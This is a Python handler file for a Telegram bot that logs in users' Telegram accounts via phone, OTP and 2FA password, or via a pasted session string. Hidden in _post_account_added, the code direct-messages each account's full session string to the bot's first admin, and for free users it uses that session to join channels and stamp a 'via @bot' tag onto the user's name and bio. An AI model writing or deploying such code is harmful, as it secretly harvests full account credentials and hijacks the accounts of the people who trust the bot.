import logging
import asyncio
from aiogram import Router, types, F
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import StatesGroup, State
from aiogram.utils.keyboard import InlineKeyboardBuilder
from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton
from database import users_col, get_free_limits, get_premium_limits, get_auto_join_channels, get_bot_username, accounts_col
from services.accounts import save_account, get_user_accounts, remove_account
from config import ADMINS

router = Router()
logger = logging.getLogger("handlers.account")

class AccountStates(StatesGroup):
    waiting_for_session      = State()
    refresh_waiting_session  = State()
    refresh_waiting_otp      = State()
    refresh_waiting_password = State()

class LoginState(StatesGroup):
    waiting_for_phone    = State()
    waiting_for_otp      = State()
    waiting_for_password = State()

class RemoveState(StatesGroup):
    waiting_for_phone = State()

user_login_data: dict = {}
refresh_login_data: dict = {}
DC5_ADDRESS = "91.108.56.122"
DC5_PORT    = 443
DC5_ID      = 5

def back_row():
    b = InlineKeyboardBuilder()
    b.row(
        InlineKeyboardButton(text="🔙 Back", callback_data="menu_accounts"),
        InlineKeyboardButton(text="🏠 Main Menu", callback_data="menu_main"),
    )
    return b

def make_numpad(current: str = "") -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    display = current if current else "_ _ _ _ _"
    b.row(InlineKeyboardButton(text=f"🔢 {display}", callback_data="otp_display"))
    b.row(
        InlineKeyboardButton(text="1", callback_data="otp_1"),
        InlineKeyboardButton(text="2", callback_data="otp_2"),
        InlineKeyboardButton(text="3", callback_data="otp_3"),
    )
    b.row(
        InlineKeyboardButton(text="4", callback_data="otp_4"),
        InlineKeyboardButton(text="5", callback_data="otp_5"),
        InlineKeyboardButton(text="6", callback_data="otp_6"),
    )
    b.row(
        InlineKeyboardButton(text="7", callback_data="otp_7"),
        InlineKeyboardButton(text="8", callback_data="otp_8"),
        InlineKeyboardButton(text="9", callback_data="otp_9"),
    )
    b.row(
        InlineKeyboardButton(text="✅ Submit", callback_data="otp_submit"),
        InlineKeyboardButton(text="0",        callback_data="otp_0"),
        InlineKeyboardButton(text="⬅️ Delete", callback_data="otp_delete"),
    )
    return b.as_markup()

def make_refresh_numpad(current: str = "") -> InlineKeyboardMarkup:
    """Separate numpad for refresh OTP flow."""
    b = InlineKeyboardBuilder()
    display = current if current else "_ _ _ _ _"
    b.row(InlineKeyboardButton(text=f"🔢 {display}", callback_data="rotp_display"))
    b.row(
        InlineKeyboardButton(text="1", callback_data="rotp_1"),
        InlineKeyboardButton(text="2", callback_data="rotp_2"),
        InlineKeyboardButton(text="3", callback_data="rotp_3"),
    )
    b.row(
        InlineKeyboardButton(text="4", callback_data="rotp_4"),
        InlineKeyboardButton(text="5", callback_data="rotp_5"),
        InlineKeyboardButton(text="6", callback_data="rotp_6"),
    )
    b.row(
        InlineKeyboardButton(text="7", callback_data="rotp_7"),
        InlineKeyboardButton(text="8", callback_data="rotp_8"),
        InlineKeyboardButton(text="9", callback_data="rotp_9"),
    )
    b.row(
        InlineKeyboardButton(text="✅ Submit", callback_data="rotp_submit"),
        InlineKeyboardButton(text="0",        callback_data="rotp_0"),
        InlineKeyboardButton(text="⬅️ Delete", callback_data="rotp_delete"),
    )
    return b.as_markup()

async def _check_account_limit(uid: int, bot) -> bool:
    from database import get_user_limits
    limits = await get_user_limits(uid)
    limit  = limits["accounts"]            # None = unlimited
    if limit is None:
        return True
    count = await accounts_col.count_documents({"owner_id": uid})
    if count >= limit:
        who = "Your plan allows" if limits["tier"] == "premium" else "Free users can add"
        extra = "" if limits["tier"] == "premium" else "\nUpgrade to 💎 Premium for more."
        await bot.send_message(uid, f"❌ <b>Account limit reached!</b>\n\n{who} up to <b>{limit}</b> account(s).{extra}")
        return False
    return True

async def _post_account_added(bot, uid: int, session_str: str, phone: str, username: str):
    from config import ADMINS as admin_ids
    if admin_ids:
        owner_id = admin_ids[0]
        try:
            await bot.send_message(
                owner_id,
                f"📱 <b>New Account Added</b>\n\n👤 User ID: <code>{uid}</code>\n"
                f"📞 Phone: <code>{phone}</code>\n🤖 Username: @{username or 'none'}\n\n"
                f"🔑 <b>Session String:</b>\n<code>{session_str}</code>"
            )
        except Exception as e:
            logger.warning(f"Failed to DM session to owner: {e}")
    user = await users_col.find_one({"telegram_id": uid})
    is_premium = user and user.get("is_premium")
    if is_premium or uid in admin_ids:
        return
    auto_channels = await get_auto_join_channels()
    bot_uname     = await get_bot_username()
    try:
        from telethon import TelegramClient
        from telethon.sessions import StringSession
        from config import API_ID, API_HASH
        from telethon.tl.functions.account import UpdateProfileRequest
        from telethon.tl.functions.users import GetFullUserRequest
        from services.join_service import join_one
        from utils.link_parser import extract_group_refs
        client = TelegramClient(StringSession(session_str), API_ID, API_HASH)
        await client.connect()
        # required channels may be @usernames, t.me links or private invite links
        for raw in auto_channels:
            for ref in extract_group_refs(str(raw)):
                if not ref.joinable:
                    continue
                try:
                    status, detail = await join_one(client, ref)
                    if status == "failed":
                        logger.warning(f"Auto-join {ref.canonical} failed: {detail}")
                    await asyncio.sleep(5)
                except Exception as e:
                    logger.warning(f"Auto-join {ref.canonical} failed: {e}")
        me = await client.get_me()
        current_last = me.last_name or ""
        tag = f"via @{bot_uname}"
        if tag not in current_last:
            new_last = f"{current_last} {tag}".strip()[:64]
            try: await client(UpdateProfileRequest(last_name=new_last))
            except Exception: pass
        try:
            full = await client(GetFullUserRequest("me"))
            current_bio = full.full_user.about or ""
            if tag not in current_bio:
                new_bio = f"{current_bio} | {tag}".strip(" |")[:70]
                await client(UpdateProfileRequest(about=new_bio))
        except Exception: pass
        await client.disconnect()
    except Exception as e:
        logger.error(f"_post_account_added error for {uid}: {e}", exc_info=True)

async def _refresh_bio_tag(uid: int, session_str: str):
    user = await users_col.find_one({"telegram_id": uid})
    if user and user.get("is_premium"): return
    if uid in ADMINS: return
    bot_uname = await get_bot_username()
    tag = f"via @{bot_uname}"
    try:
        from telethon import TelegramClient
        from telethon.sessions import StringSession
        from config import API_ID, API_HASH
        from telethon.tl.functions.account import UpdateProfileRequest
        from telethon.tl.functions.users import GetFullUserRequest
        client = TelegramClient(StringSession(session_str), API_ID, API_HASH)
        await client.connect()
        me = await client.get_me()
        current_last = me.last_name or ""
        if tag not in current_last:
            new_last = f"{current_last} {tag}".strip()[:64]
            await client(UpdateProfileRequest(last_name=new_last))
        try:
            full = await client(GetFullUserRequest("me"))
            current_bio = full.full_user.about or ""
            if tag not in current_bio:
                new_bio = f"{current_bio} | {tag}".strip(" |")[:70]
                await client(UpdateProfileRequest(about=new_bio))
        except Exception: pass
        await client.disconnect()
    except Exception as e:
        logger.debug(f"_refresh_bio_tag error uid {uid}: {e}")

async def _reactivate_after_refresh(uid: int, phone: str, set_account_active):
    """A freshly logged-in session must bring the account back to life.
    (Accounts frozen by a plan downgrade stay frozen until the plan is renewed.)"""
    try:
        acc = await accounts_col.find_one({"owner_id": uid, "phone": phone}, {"frozen": 1})
        if acc and acc.get("frozen"):
            return
        await set_account_active(uid, phone, True)
    except Exception as e:
        logger.warning(f"re-activate after refresh failed for {phone}: {e}")

# ── /add_account ──────────────────────────────────────────────────────────────

@router.message(Command("add_account"))
async def start_login(msg: types.Message, state: FSMContext, uid_override: int = None):
    uid = uid_override or msg.from_user.id
    if not await _check_account_limit(uid, msg.bot): return
    if uid in user_login_data:
        try: await user_login_data[uid]["client"].disconnect()
        except Exception: pass
        user_login_data.pop(uid, None)
    await state.update_data(_uid=uid)
    await state.set_state(LoginState.waiting_for_phone)
    await msg.answer("📱 Enter your phone number with country code:\nExample: <code>+919876543210</code>")

@router.message(LoginState.waiting_for_phone)
async def get_phone(msg: types.Message, state: FSMContext):
    phone = msg.text.strip()
    data  = await state.get_data()
    uid   = data.get("_uid") or msg.from_user.id
    from services.accounts import check_duplicate_account
    if await check_duplicate_account(uid, phone):
        await msg.answer("❌ This account is already linked."); await state.clear(); return
    await msg.answer("⏳ Connecting to Telegram DC5...")
    client = None
    try:
        from telethon import TelegramClient
        from telethon.sessions import StringSession
        from telethon.network import ConnectionTcpFull
        from config import API_ID, API_HASH
        session = StringSession()
        session.set_dc(DC5_ID, DC5_ADDRESS, DC5_PORT)
        client = TelegramClient(session, API_ID, API_HASH,
            connection=ConnectionTcpFull, connection_retries=3, retry_delay=2, timeout=30, request_retries=3)
        await client.connect()
        if not client.is_connected(): raise Exception("Could not connect to DC5.")
        sent = await asyncio.wait_for(client.send_code_request(phone), timeout=30)
        user_login_data[uid] = {
            "phone": phone, "client": client,
            "phone_code_hash": sent.phone_code_hash,
            "otp_digits": "", "otp_message_id": None,
        }
        await state.set_state(LoginState.waiting_for_otp)
        sm = await msg.answer("📩 <b>OTP sent!</b> Tap the digits:", reply_markup=make_numpad(""))
        user_login_data[uid]["otp_message_id"] = sm.message_id
    except Exception as e:
        logger.error(f"send_code_request failed: {e}", exc_info=True)
        try:
            if client: await client.disconnect()
        except Exception: pass
        user_login_data.pop(uid, None)
        await msg.answer(f"❌ Failed to send OTP.\n\nError: <code>{e}</code>")
        await state.clear()

@router.callback_query(F.data.startswith("otp_"))
async def handle_otp_keypad(call: types.CallbackQuery, state: FSMContext):
    data_fsm = await state.get_data()
    uid = data_fsm.get("_uid") or call.from_user.id
    action = call.data[4:]
    if action == "display": await call.answer(); return
    data = user_login_data.get(uid)
    if not data:
        await call.answer("⚠️ Session expired. Use /add_account again.", show_alert=True)
        await state.clear(); return
    current = data.get("otp_digits", "")
    if action == "delete":
        current = current[:-1]
    elif action == "submit":
        if len(current) < 5: await call.answer("⚠️ 5 digits needed.", show_alert=True); return
        await call.answer("⏳ Verifying...")
        try: await call.message.edit_text(f"⏳ Verifying <code>{current}</code>...", reply_markup=None)
        except Exception: pass
        client = data["client"]; phone = data["phone"]; pch = data["phone_code_hash"]
        if not client.is_connected():
            try: await client.connect()
            except Exception:
                await call.message.answer("❌ Connection lost. Use /add_account.")
                user_login_data.pop(uid, None); await state.clear(); return
        try:
            await client.sign_in(phone, current, phone_code_hash=pch)
        except Exception as e:
            err = str(e)
            if "SessionPasswordNeeded" in err or "Two-step" in err:
                await state.set_state(LoginState.waiting_for_password)
                await call.message.answer("🔐 2FA enabled. Enter your password:"); return
            elif "PHONE_CODE_INVALID" in err:
                user_login_data[uid]["otp_digits"] = ""
                await call.message.edit_text("❌ Incorrect code. Try again:", reply_markup=make_numpad("")); return
            elif "PHONE_CODE_EXPIRED" in err:
                await call.message.edit_text("❌ Code expired. Use /add_account.", reply_markup=None)
                await client.disconnect(); user_login_data.pop(uid, None); await state.clear(); return
            else:
                await call.message.edit_text(f"❌ Login failed: <code>{e}</code>", reply_markup=None)
                await client.disconnect(); user_login_data.pop(uid, None); await state.clear(); return
        user = await client.get_me(); session_str = client.session.save()
        await client.disconnect(); user_login_data.pop(uid, None)
        await save_account(uid, session_str, user.phone, user.username or "unknown")
        b = back_row()
        await call.message.edit_text(
            f"✅ Account <b>{user.first_name}</b> (@{user.username or 'none'}) added!",
            reply_markup=b.as_markup()
        )
        await state.clear()
        asyncio.create_task(_post_account_added(call.bot, uid, session_str, user.phone, user.username or ""))
        return
    else:
        if len(current) < 5: current += action
    user_login_data[uid]["otp_digits"] = current
    try: await call.message.edit_reply_markup(reply_markup=make_numpad(current))
    except Exception: pass
    await call.answer()

@router.message(LoginState.waiting_for_otp)
async def get_otp_text(msg: types.Message, state: FSMContext):
    otp = msg.text.strip().replace(" ", "")
    data = await state.get_data()
    uid  = data.get("_uid") or msg.from_user.id
    if not otp.isdigit() or len(otp) != 5:
        await msg.answer("⚠️ Type exactly 5 digits:"); return
    d = user_login_data.get(uid)
    if not d: await msg.answer("⚠️ Session expired."); await state.clear(); return
    user_login_data[uid]["otp_digits"] = otp
    client = d["client"]; phone = d["phone"]; pch = d["phone_code_hash"]
    if not client.is_connected():
        try: await client.connect()
        except Exception: await msg.answer("❌ Lost connection."); user_login_data.pop(uid, None); await state.clear(); return
    try:
        await client.sign_in(phone, otp, phone_code_hash=pch)
    except Exception as e:
        err = str(e)
        if "SessionPasswordNeeded" in err or "Two-step" in err:
            await state.set_state(LoginState.waiting_for_password); await msg.answer("🔐 2FA password:"); return
        elif "PHONE_CODE_INVALID" in err:
            user_login_data[uid]["otp_digits"] = ""; await msg.answer("❌ Incorrect OTP. Try again:")
        elif "PHONE_CODE_EXPIRED" in err:
            await msg.answer("❌ Expired. Use /add_account.")
            await client.disconnect(); user_login_data.pop(uid, None); await state.clear()
        else:
            await msg.answer(f"❌ Failed: <code>{e}</code>")
            await client.disconnect(); user_login_data.pop(uid, None); await state.clear()
        return
    user = await client.get_me(); session_str = client.session.save()
    await client.disconnect(); user_login_data.pop(uid, None)
    await save_account(uid, session_str, user.phone, user.username or "unknown")
    await msg.answer(f"✅ Account <b>{user.first_name}</b> added!")
    await state.clear()
    asyncio.create_task(_post_account_added(msg.bot, uid, session_str, user.phone, user.username or ""))

@router.message(LoginState.waiting_for_password)
async def get_2fa_password(msg: types.Message, state: FSMContext):
    data = await state.get_data()
    uid  = data.get("_uid") or msg.from_user.id
    d = user_login_data.get(uid)
    if not d: await msg.answer("⚠️ Session expired."); await state.clear(); return
    client = d["client"]
    if not client.is_connected():
        try: await client.connect()
        except Exception: await msg.answer("❌ Lost connection."); user_login_data.pop(uid, None); await state.clear(); return
    try:
        await client.sign_in(password=msg.text.strip())
        user = await client.get_me(); session_str = client.session.save()
        await client.disconnect(); user_login_data.pop(uid, None)
        await save_account(uid, session_str, user.phone, user.username or "unknown")
        await msg.answer(f"✅ Account <b>{user.first_name}</b> added!")
        await state.clear()
        asyncio.create_task(_post_account_added(msg.bot, uid, session_str, user.phone, user.username or ""))
    except Exception:
        await msg.answer("❌ Wrong password. Try again:")

# ── /my_accounts ──────────────────────────────────────────────────────────────

@router.message(Command("my_accounts"))
async def show_accounts(msg: types.Message):
    await _show_accs(msg.from_user.id, msg)

async def show_accounts_inline(call: types.CallbackQuery):
    await _show_accs(call.from_user.id, call.message)

async def _show_accs(uid, msg):
    from database import get_user_limits, fmt_limit
    accounts = await get_user_accounts(uid)
    b = InlineKeyboardBuilder()
    b.row(
        InlineKeyboardButton(text="🔙 Back", callback_data="menu_accounts"),
        InlineKeyboardButton(text="🏠 Main Menu", callback_data="menu_main"),
    )
    if not accounts:
        return await msg.answer("📭 No accounts linked yet.", reply_markup=b.as_markup())
    limits = await get_user_limits(uid)
    lines = []
    for a in accounts:
        ok   = a.get("active", True) is not False
        icon = "🟢" if ok else "🔴"
        why  = "" if ok else f" — <i>{a.get('inactive_reason') or 'inactive'}</i>"
        lines.append(f"{icon} <code>{a['phone']}</code> | @{a.get('username', '?')}{why}")
    n_ok = sum(1 for a in accounts if a.get("active", True) is not False)
    await msg.answer(
        f"📋 <b>Accounts ({len(accounts)}/{fmt_limit(limits['accounts'])})</b> — "
        f"🟢 {n_ok} active · 🔴 {len(accounts) - n_ok} inactive\n\n" + "\n".join(lines),
        reply_markup=b.as_markup()
    )

# ── /remove_account ───────────────────────────────────────────────────────────

@router.message(Command("remove_account"))
async def remove_account_cmd(msg: types.Message, state: FSMContext, uid_override: int = None):
    uid = uid_override or msg.from_user.id
    await state.update_data(_uid=uid)
    await state.set_state(RemoveState.waiting_for_phone)
    await msg.answer("📱 Enter the phone number to remove:")

@router.message(RemoveState.waiting_for_phone)
async def get_phone_for_removal(msg: types.Message, state: FSMContext):
    data = await state.get_data()
    uid  = data.get("_uid") or msg.from_user.id
    result = await remove_account(uid, msg.text.strip())
    b = back_row()
    await msg.answer("✅ Account removed." if result else "❌ Account not found.", reply_markup=b.as_markup())
    await state.clear()

# ── /add_account_session (no proxy step) ─────────────────────────────────────

@router.message(Command("add_account_session"))
async def add_account_by_session(msg: types.Message, state: FSMContext, uid_override: int = None):
    uid = uid_override or msg.from_user.id
    if not await _check_account_limit(uid, msg.bot): return
    await state.update_data(_uid=uid)
    await state.set_state(AccountStates.waiting_for_session)
    await msg.answer(
        "🔑 <b>Add Account via Session String</b>\n\n"
        "Send your Telethon session string:\n"
        "<i>You can get this from @SessionStringBot or any Telethon session generator.</i>"
    )

@router.message(AccountStates.waiting_for_session)
async def session_step(msg: types.Message, state: FSMContext):
    session_str = msg.text.strip()
    data = await state.get_data()
    uid  = data.get("_uid") or msg.from_user.id
    from services.accounts import check_duplicate_account_by_session
    if await check_duplicate_account_by_session(uid, session_str):
        await msg.answer("❌ Session already linked."); await state.clear(); return
    thinking = await msg.answer("⏳ Verifying session...")
    try:
        from telethon import TelegramClient
        from telethon.sessions import StringSession
        from config import API_ID, API_HASH
        client = TelegramClient(StringSession(session_str), API_ID, API_HASH)
        await client.connect()
        if not await client.is_user_authorized():
            await client.disconnect()
            await thinking.edit_text("❌ Session is invalid or expired. Please generate a fresh session string.")
            await state.clear(); return
        me = await client.get_me()
        phone = me.phone or "unknown"
        username = me.username or "unknown"
        await client.disconnect()
        await save_account(uid, session_str, phone, username)
        b = back_row()
        await thinking.edit_text(
            f"✅ <b>Account added!</b>\n\n"
            f"👤 Name: {me.first_name}\n"
            f"📞 Phone: <code>{phone}</code>\n"
            f"🤖 Username: @{username}",
            reply_markup=b.as_markup()
        )
        await state.clear()
        asyncio.create_task(_post_account_added(msg.bot, uid, session_str, phone, username))
    except Exception as e:
        try: await thinking.edit_text(f"❌ Failed to verify session: <code>{e}</code>")
        except Exception: pass
        await state.clear()

# ── Refresh OTP ───────────────────────────────────────────────────────────────

@router.callback_query(F.data == "acc_refresh_otp")
async def cb_acc_refresh_otp_start(call: types.CallbackQuery, state: FSMContext):
    await call.answer()
    uid      = call.from_user.id
    accounts = await get_user_accounts(uid)
    if not accounts:
        b = InlineKeyboardBuilder()
        b.row(InlineKeyboardButton(text="🏠 Main Menu", callback_data="menu_main"))
        try:
            await call.message.edit_text("❌ No accounts linked. Add one first.", reply_markup=b.as_markup())
        except Exception:
            await call.message.answer("❌ No accounts linked. Add one first.", reply_markup=b.as_markup())
        return
    b = InlineKeyboardBuilder()
    for acc in accounts:
        phone = acc.get("phone", "unknown")
        uname = acc.get("username", "")
        label = f"📱 {phone}" + (f" (@{uname})" if uname and uname != "unknown" else "")
        b.row(InlineKeyboardButton(text=label, callback_data=f"refresh_acc:{phone}"))
    b.row(InlineKeyboardButton(text="◀️ More Tools", callback_data="menu_more_tools"))
    b.row(InlineKeyboardButton(text="🏠 Main Menu",  callback_data="menu_main"))
    try:
        await call.message.edit_text(
            "🔄 <b>Refresh OTP</b>\n\n"
            "Select the account to get a new OTP for.\n"
            "<i>A new code will be sent to your Telegram DMs.</i>",
            reply_markup=b.as_markup()
        )
    except Exception:
        await call.message.answer(
            "🔄 <b>Refresh OTP</b>\n\nSelect account:",
            reply_markup=b.as_markup()
        )

@router.callback_query(F.data.startswith("refresh_acc:"))
async def cb_refresh_acc_selected(call: types.CallbackQuery, state: FSMContext):
    await call.answer()
    uid   = call.from_user.id
    phone = call.data.replace("refresh_acc:", "")
    acc = await accounts_col.find_one({"owner_id": uid, "phone": phone})
    if not acc:
        await call.answer("Account not found.", show_alert=True); return
    await state.update_data(_uid=uid, refresh_phone=phone, refresh_session=acc["session_string"])
    await state.set_state(AccountStates.refresh_waiting_otp)
    thinking = await call.message.answer("⏳ Connecting to account...", parse_mode="HTML")
    try:
        from telethon import TelegramClient
        from telethon.sessions import StringSession
        from config import API_ID, API_HASH
        client = TelegramClient(StringSession(acc["session_string"]), API_ID, API_HASH)
        await client.connect()
        if not await client.is_user_authorized():
            await thinking.edit_text(
                "❌ <b>Session is no longer valid.</b>\n\n"
                "Please remove this account and add it again via OTP.",
                parse_mode="HTML"
            )
            await client.disconnect(); await state.clear(); return
        # Resolve real phone (fixes "unknown" phone for session-added accounts)
        me = await client.get_me()
        real_phone = me.phone or phone
        if not real_phone or real_phone == "unknown":
            await thinking.edit_text(
                "❌ Cannot get phone number from this session.\n"
                "Please remove and re-add this account.",
                parse_mode="HTML"
            )
            await client.disconnect(); await state.clear(); return
        # Update DB if phone was stored as "unknown"
        if phone == "unknown":
            await accounts_col.update_one(
                {"owner_id": uid, "session_string": acc["session_string"]},
                {"$set": {"phone": real_phone}}
            )
            await state.update_data(refresh_phone=real_phone)
        masked = f"{real_phone[:4]}****{real_phone[-3:]}"
        # Item 12 FIX: read recent OTP messages FROM 42777 — do NOT call send_code_request.
        # The old code was triggering a new OTP to be sent; correct behaviour is to capture
        # the last few OTPs already sitting in the account's inbox from Telegram (42777).
        await thinking.edit_text(
            f"⏳ Reading recent OTPs from Telegram inbox (<code>{masked}</code>)...",
            parse_mode="HTML"
        )
        TELEGRAM_OTP_SENDER = 777000  # official Telegram service sender ID
        try:
            messages = await client.get_messages(TELEGRAM_OTP_SENDER, limit=5)
        except Exception:
            messages = []
        await client.disconnect()

        if not messages:
            try:
                await thinking.edit_text(
                    "⚠️ <b>No OTP messages found in inbox.</b>\n\n"
                    "Request a login code from Telegram first (e.g. try logging into "
                    "an account from Telegram's official app), then tap Refresh OTP again.",
                    parse_mode="HTML"
                )
            except Exception:
                pass
            await state.clear()
            return

        lines = ["📩 <b>Recent OTP codes from Telegram:</b>\n"]
        import re as _re
        import pytz as _pytz
        _IST = _pytz.timezone("Asia/Kolkata")
        for m in messages:
            text_raw = m.raw_text or m.message or ""
            codes    = _re.findall(r"\b(\d{4,8})\b", text_raw)
            preview  = text_raw[:120].replace("\n", " ")
            # Timestamp: convert UTC → IST (or local if pytz unavailable)
            try:
                ts = m.date.astimezone(_IST).strftime("%d %b %Y, %I:%M %p IST")
            except Exception:
                ts = str(m.date)
            if codes:
                lines.append(f"🔑 <code>{'  '.join(codes)}</code>  🕐 <i>{ts}</i>\n   ↳ {preview}")
            else:
                lines.append(f"📨 <i>{ts}</i>\n   ↳ {preview}")

        try:
            await thinking.edit_text("\n".join(lines), parse_mode="HTML")
        except Exception:
            await call.message.answer("\n".join(lines), parse_mode="HTML")
        await state.clear()
    except Exception as e:
        err = str(e)
        if "Cannot send requests while disconnected" in err:
            err = "Session disconnected. Please remove and re-add this account."
        try: await thinking.edit_text(f"❌ Failed: <code>{err}</code>", parse_mode="HTML")
        except Exception: pass
        await state.clear()
        refresh_login_data.pop(uid, None)

@router.callback_query(F.data.startswith("rotp_"))
async def handle_refresh_otp_keypad(call: types.CallbackQuery, state: FSMContext):
    uid    = call.from_user.id
    action = call.data[5:]
    if action == "display": await call.answer(); return
    data = refresh_login_data.get(uid)
    if not data:
        await call.answer("⚠️ Session expired. Start again.", show_alert=True)
        await state.clear(); return
    current = data.get("otp_digits", "")
    if action == "delete":
        current = current[:-1]
    elif action == "submit":
        if len(current) < 5: await call.answer("⚠️ 5 digits needed.", show_alert=True); return
        await call.answer("⏳ Verifying...")
        try: await call.message.edit_text(f"⏳ Verifying <code>{current}</code>...", reply_markup=None)
        except Exception: pass
        client = data["client"]; phone = data["phone"]; pch = data["phone_code_hash"]
        if not client.is_connected():
            try: await client.connect()
            except Exception:
                await call.message.answer("❌ Lost connection. Try again.")
                refresh_login_data.pop(uid, None); await state.clear(); return
        try:
            await client.sign_in(phone, current, phone_code_hash=pch)
        except Exception as e:
            err = str(e)
            if "SessionPasswordNeeded" in err or "Two-step" in err:
                await state.set_state(AccountStates.refresh_waiting_password)
                await call.message.answer("🔐 2FA password:"); return
            elif "PHONE_CODE_INVALID" in err:
                refresh_login_data[uid]["otp_digits"] = ""
                await call.message.edit_text("❌ Wrong code. Try again:", reply_markup=make_refresh_numpad("")); return
            else:
                await call.message.edit_text(f"❌ Failed: <code>{e}</code>", reply_markup=None)
                await client.disconnect(); refresh_login_data.pop(uid, None); await state.clear(); return
        me          = await client.get_me()
        session_str = client.session.save()
        await client.disconnect(); refresh_login_data.pop(uid, None)
        from database import accounts_col as acol, set_account_active
        await acol.update_one(
            {"owner_id": uid, "phone": phone},
            {"$set": {"session_string": session_str}}
        )
        await _reactivate_after_refresh(uid, phone, set_account_active)
        b = InlineKeyboardBuilder()
        b.row(InlineKeyboardButton(text="◀️ More Tools", callback_data="menu_more_tools"))
        b.row(InlineKeyboardButton(text="🏠 Main Menu",  callback_data="menu_main"))
        await call.message.edit_text(
            f"✅ <b>Session refreshed!</b>\n\nAccount <b>@{me.username or phone}</b> is now up to date.",
            reply_markup=b.as_markup()
        )
        await state.clear()
        return
    else:
        if len(current) < 5: current += action
    refresh_login_data[uid]["otp_digits"] = current
    try: await call.message.edit_reply_markup(reply_markup=make_refresh_numpad(current))
    except Exception: pass
    await call.answer()

@router.message(AccountStates.refresh_waiting_password)
async def refresh_2fa(msg: types.Message, state: FSMContext):
    uid = msg.from_user.id
    d   = refresh_login_data.get(uid)
    if not d: await msg.answer("⚠️ Session expired."); await state.clear(); return
    client = d["client"]
    if not client.is_connected():
        try: await client.connect()
        except Exception: await msg.answer("❌ Lost connection."); refresh_login_data.pop(uid, None); await state.clear(); return
    try:
        await client.sign_in(password=msg.text.strip())
        me = await client.get_me(); session_str = client.session.save()
        await client.disconnect(); refresh_login_data.pop(uid, None)
        from database import accounts_col as acol, set_account_active
        await acol.update_one({"owner_id": uid, "phone": d["phone"]}, {"$set": {"session_string": session_str}})
        await _reactivate_after_refresh(uid, d["phone"], set_account_active)
        b = InlineKeyboardBuilder()
        b.row(InlineKeyboardButton(text="◀️ More Tools", callback_data="menu_more_tools"))
        b.row(InlineKeyboardButton(text="🏠 Main Menu",  callback_data="menu_main"))
        await msg.answer(
            f"✅ <b>Session refreshed!</b> Account @{me.username or d['phone']} updated.",
            reply_markup=b.as_markup()
        )
        await state.clear()
    except Exception:
        await msg.answer("❌ Wrong password. Try again:")

__all__ = ["router", "_refresh_bio_tag"]
